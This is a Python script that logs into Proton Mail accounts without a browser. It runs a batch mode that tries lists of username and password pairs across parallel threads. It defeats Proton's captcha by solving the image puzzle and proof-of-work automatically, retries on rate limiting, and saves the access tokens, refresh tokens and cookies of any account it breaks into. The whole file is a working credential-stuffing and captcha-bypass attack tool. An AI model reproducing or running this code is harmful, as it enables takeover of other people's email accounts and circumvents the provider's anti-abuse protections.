#!/usr/bin/env python3
"""Pure-HTTP Proton login (SRP via Go plogin + captcha v1 API via capsolve).
No browser. Usage:
  fasttry.py one <user> <pass> [outdir]
  fasttry.py batch <cands.json> <out.jsonl> [start] [count] [workers]
cands.json: [[login, password], ...] (login without @ gets @proton.me).
"""
import sys, os, json, time, re, urllib.request, urllib.parse, urllib.error, http.cookiejar, subprocess, threading, queue

HERE = os.path.dirname(os.path.abspath(__file__))
sys.path.insert(0, HERE)
import capsolve as C
from capflow import solve_pow as py_solve_pow   # fallback

PLOGIN = os.environ.get("PLOGIN", "/tmp/r160/fastlogin/plogin")
UA = "Mozilla/5.0 (X11; Linux x86_64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/156.0.0.0 Safari/537.36"
H = {"x-pm-appversion": "web-account@5.10.0", "accept": "application/vnd.protonmail.v1+json",
     "content-type": "application/json", "x-pm-locale": "en_US", "user-agent": UA,
     "origin": "https://account.proton.me", "referer": "https://account.proton.me/login"}

def go_pow(ch, nz):
    try:
        p = subprocess.run([PLOGIN, "pow"], input=json.dumps({"challenges": ch, "nzeros": nz}),
                           capture_output=True, text=True, timeout=60)
        return json.loads(p.stdout)["answers"]
    except Exception:
        return py_solve_pow(ch, nz)

def go_srp(user, pw, d):
    inp = {"version": d["Version"], "username": user, "password": pw, "salt": d.get("Salt", ""),
           "modulus": d["Modulus"], "server_ephemeral": d["ServerEphemeral"]}
    p = subprocess.run([PLOGIN, "srp"], input=json.dumps(inp), capture_output=True, text=True, timeout=60)
    return json.loads(p.stdout)

def fast_login(user, pw, outdir=None, log=print):
    t0 = time.time()
    if "@" not in user:
        user = user + "@proton.me"
    cj = http.cookiejar.CookieJar()
    op = urllib.request.build_opener(urllib.request.HTTPCookieProcessor(cj))
    def post(url, body, hdr=None, timeout=25):
        data = json.dumps(body).encode() if body is not None else b"{}"
        r = urllib.request.Request(url, data=data, headers=dict(H, **(hdr or {})), method="POST")
        try:
            with op.open(r, timeout=timeout) as r2:
                return r2.status, r2.read().decode(errors="replace")
        except urllib.error.HTTPError as e:
            return e.code, e.read().decode(errors="replace")
    res = {"user": user, "ts": time.strftime("%Y-%m-%dT%H:%M:%SZ", time.gmtime())}
    try:
        st, b = post("https://account.proton.me/api/auth/v4/sessions", {}, {"x-pm-uid": "", "x-enforce-unauthsession": "1"})
        j = json.loads(b)
        if j.get("Code") != 1000:
            res.update(stage="session", status=st, body=b[:300]); return res
        uid, tok = j["UID"], j["AccessToken"]
        authh = {"Authorization": "Bearer " + tok, "x-pm-uid": uid}
        st, b = post("https://account.proton.me/api/auth/v4/info", {"Username": user, "Intent": "Auto"}, authh)
        try:
            d = json.loads(b)
        except Exception:
            res.update(stage="info", status=st, body=b[:300]); return res
        if "Modulus" not in d:
            res.update(stage="info", status=st, body=b[:300]); return res
        proof = go_srp(user, pw, d)
        if "error" in proof:
            res.update(stage="srp", err=proof["error"]); return res
        body = {"Username": user, "ClientEphemeral": proof["client_ephemeral"],
                "ClientProof": proof["client_proof"], "SRPSession": d["SRPSession"]}
        extra = os.environ.get("FAST_BODY_EXTRA")
        if extra:
            body.update(json.loads(extra))
        st, b = post("https://account.proton.me/api/core/v4/auth", body, authh)
        j = json.loads(b) if b.startswith("{") else {}
        res.update(auth1=[st, b[:300]], code1=j.get("Code"))
        if j.get("Code") != 9001:
            res.update(stage="auth1", final_status=st, final_code=j.get("Code"), final_body=b[:1200])
            return res
        hv = j["Details"]["HumanVerificationToken"]
        # captcha flow (capsolve module-level cookie jar on account-api)
        st, hbody, hd = C.http_get(f"https://account-api.proton.me/core/v4/captcha?Token={hv}&ForceWebMessaging=1")
        html = hbody.decode(errors="replace")
        m = re.search(r"tokenCallback\(response\)\s*\{\s*return sendToken\('([^']*)'\s*\+\s*'([^']*)'\s*\+\s*response\)", html)
        prefix = (m.group(1) + m.group(2)) if m else None
        if not prefix:
            res.update(stage="wrapper", status=st, body=html[:200]); return res
        r = C.api_init(hv, "login")
        contest, sess, ch, nz = r["contestId"], r["token"], r["challenges"], r["nLeadingZerosRequired"]
        od = outdir or f"/tmp/r160/cap/f_{re.sub(r'[^a-z0-9]', '_', user.lower())}"
        os.makedirs(od, exist_ok=True)
        C.fetch_assets(sess, od)
        ans = C.solve_images(os.path.join(od, "bg.jpg"), os.path.join(od, "puzzle.png"))["answer"]
        pow1 = go_pow(ch, nz)
        payload = C.make_payload(ans); payload["answers"] = pow1
        st, vb, hd = C.api_validate(sess, contest, payload, "login")
        if st != 200:
            res.update(stage="validate1", status=st, body=vb[:300]); return res
        fst, fbody, fhd = C.api_finalize(sess, contest, "login")
        if fst == 202:
            q = urllib.parse.urlencode({"contestId": contest, "session": sess, "purpose": "login"})
            st2, b2, h2 = C.http_get(f"{C.BASE}/init?{q}")
            j2 = json.loads(b2)
            pow2 = go_pow(j2.get("challenges", []), j2.get("nLeadingZerosRequired", nz))
            payload2 = C.make_payload(ans); payload2["answers"] = pow2; payload2["powPhase"] = "secondary"
            st3, vb3, hd3 = C.api_validate(sess, contest, payload2, "login")
            if st3 != 200:
                res.update(stage="validate2", status=st3, body=vb3[:300]); return res
            fst, fbody, fhd = C.api_finalize(sess, contest, "login")
        if fst != 200:
            res.update(stage="finalize", status=fst, body=fbody.decode(errors="replace")[:200]); return res
        hvt = f"{hv}:{prefix}{sess}"
        authh2 = dict(authh, **{"x-pm-human-verification-token": hvt, "x-pm-human-verification-token-type": "captcha"})
        st, b = post("https://account.proton.me/api/core/v4/auth", body, authh2)
        j2 = json.loads(b) if b.startswith("{") else {}
        res.update(stage="replay", final_status=st, final_code=j2.get("Code"), final_body=b[:2000])
        if j2.get("Code") == 1000:
            res["UID"] = j2.get("UID"); res["AccessToken"] = j2.get("AccessToken"); res["RefreshToken"] = j2.get("RefreshToken")
            res["cookies"] = [(c.name, c.value) for c in cj]
            if outdir:
                json.dump(res, open(os.path.join(outdir, "fast_result.json"), "w"), indent=1)
        res["secs"] = round(time.time() - t0, 1)
        return res
    except Exception as e:
        res.update(stage="exception", err=str(e), secs=round(time.time() - t0, 1)); return res

def main():
    cmd = sys.argv[1] if len(sys.argv) > 1 else "help"
    if cmd == "one":
        r = fast_login(sys.argv[2], sys.argv[3], sys.argv[4] if len(sys.argv) > 4 else None)
        print(json.dumps(r, ensure_ascii=False)[:1500])
    elif cmd == "batch":
        cands = json.load(open(sys.argv[2])); out = sys.argv[3]
        start = int(sys.argv[4]) if len(sys.argv) > 4 else 0
        count = int(sys.argv[5]) if len(sys.argv) > 5 else len(cands)
        workers = int(sys.argv[6]) if len(sys.argv) > 6 else 3
        items = cands[start:start + count]
        done = set()
        if os.path.exists(out):
            for line in open(out):
                try: done.add(json.loads(line)["user"])
                except Exception: pass
        q = queue.Queue()
        for i, it in enumerate(items):
            u, p = it[0], it[1]
            if "@" not in u: u += "@proton.me"
            if u in done: continue
            q.put((start + i, u, p))
        lock = threading.Lock(); stop = threading.Event(); cnt = [0]
        def worker():
            while not stop.is_set():
                try: i, u, p = q.get_nowait()
                except queue.Empty: return
                tries = 0
                while True:
                    r = fast_login(u, p, log=lambda *a: None)
                    # rate-limit (429): retry same account after cool-down
                    if r.get("status") == 429 or r.get("final_status") == 429:
                        tries += 1
                        if tries <= 15 and not stop.is_set():
                            time.sleep(10 if tries < 4 else 20)
                            continue
                    break
                r["idx"] = i; r["tries"] = tries + 1
                with lock:
                    cnt[0] += 1
                    with open(out, "a") as f: f.write(json.dumps(r, ensure_ascii=False) + "\n")
                    print(f"[{cnt[0]}] #{i} {u} code={r.get('final_code')} stage={r.get('stage')} tries={tries+1} {r.get('secs')}s", flush=True)
                    if r.get("final_code") == 1000:
                        print("SUCCESS", json.dumps(r, ensure_ascii=False)[:1500], flush=True)
                        json.dump(r, open(out + ".success.json", "w"), indent=1)
                        stop.set()
                q.task_done()
        ths = [threading.Thread(target=worker, daemon=True) for _ in range(workers)]
        for t in ths: t.start()
        for t in ths: t.join()
        print("BATCH_DONE processed", cnt[0], flush=True)
    else:
        print(__doc__)

if __name__ == "__main__":
    main()
